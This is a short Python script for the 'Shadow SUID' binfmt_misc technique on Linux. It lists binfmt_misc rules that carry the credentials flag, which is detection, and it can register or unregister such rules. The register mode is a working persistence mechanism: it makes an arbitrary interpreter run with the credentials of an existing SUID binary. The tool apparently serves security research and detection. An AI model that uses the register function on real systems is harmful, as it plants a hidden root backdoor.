#!/usr/bin/env python3
import os
import sys

BINFMT_MISC_DIR = r"/proc/sys/fs/binfmt_misc"


def list_sahdow_suids():
    found_shadow_suids = False
    possible_shadow_suids = [
        i for i in os.listdir(BINFMT_MISC_DIR) if i not in ["register", "status"]
    ]
    for rule in possible_shadow_suids:
        with open(os.path.join(BINFMT_MISC_DIR, rule)) as f:
            data = f.read()
            if "C" in data.split("\n")[2]:
                found_shadow_suids = True
                print("Possible Shadow SUID rule: %s" % rule)
                print("\t" + data.replace("\n", "\n\t"))
    if not found_shadow_suids:
        print("Hooray! no possible Shadow SUIDs found!")


def register_shadow_suid(rule_name, suid_path, interpreter_path):
    with open(suid_path, "rb") as f:
        hdr_bytes = f.read(128)
        hdr = "\\x" + "\\x".join(f"{b:02x}" for b in hdr_bytes)

    register_path = os.path.join(BINFMT_MISC_DIR, "register")
    with open(register_path, "wb") as f:
        data = f":{rule_name}:M::{hdr}::{interpreter_path}:C"
        f.write(data.encode("utf-8"))


def unregister_shadow_suid(rule_name):
    rule_path = os.path.join(BINFMT_MISC_DIR, rule_name)
    with open(rule_path, "wb") as f:
        f.write(b"-1")


if __name__ == "__main__":
    if len(sys.argv) == 2 and sys.argv[1] == "list":
        list_sahdow_suids()

    elif len(sys.argv) == 5 and sys.argv[1] == "register":
        _, _, rule_name, suid_path, interpreter_path = sys.argv
        if os.path.exists(os.path.join(BINFMT_MISC_DIR, rule_name)):
            print('Rule name "%s" already exists. failed.' % rule_name)
            exit()
        if not os.path.exists(suid_path):
            print('"%s" does not exist. failed.' % suid_path)
            exit()
        if not os.path.exists(interpreter_path):
            print('"%s" does not exist. failed.' % interpreter_path)
            exit()
        register_shadow_suid(rule_name, suid_path, interpreter_path)

    elif len(sys.argv) == 3 and sys.argv[1] == "unregister":
        _, _, rule_name = sys.argv
        if not os.path.exists(os.path.join(BINFMT_MISC_DIR, rule_name)):
            print('Rule name "%s" does not exist. failed.')
            exit()
        unregister_shadow_suid(rule_name)
    else:
        print("Usage:")
        print("List all Shadow SUIDs:\n\t%s list" % sys.argv[0])
        print(
            "Register Shadow SUID:\n\t%s register <rule_name> <suid_path> <interpreter_path>"
            % sys.argv[0]
        )
        print("Unregister Shadow SUID:\n\t%s unregister <rule_name>" % sys.argv[0])
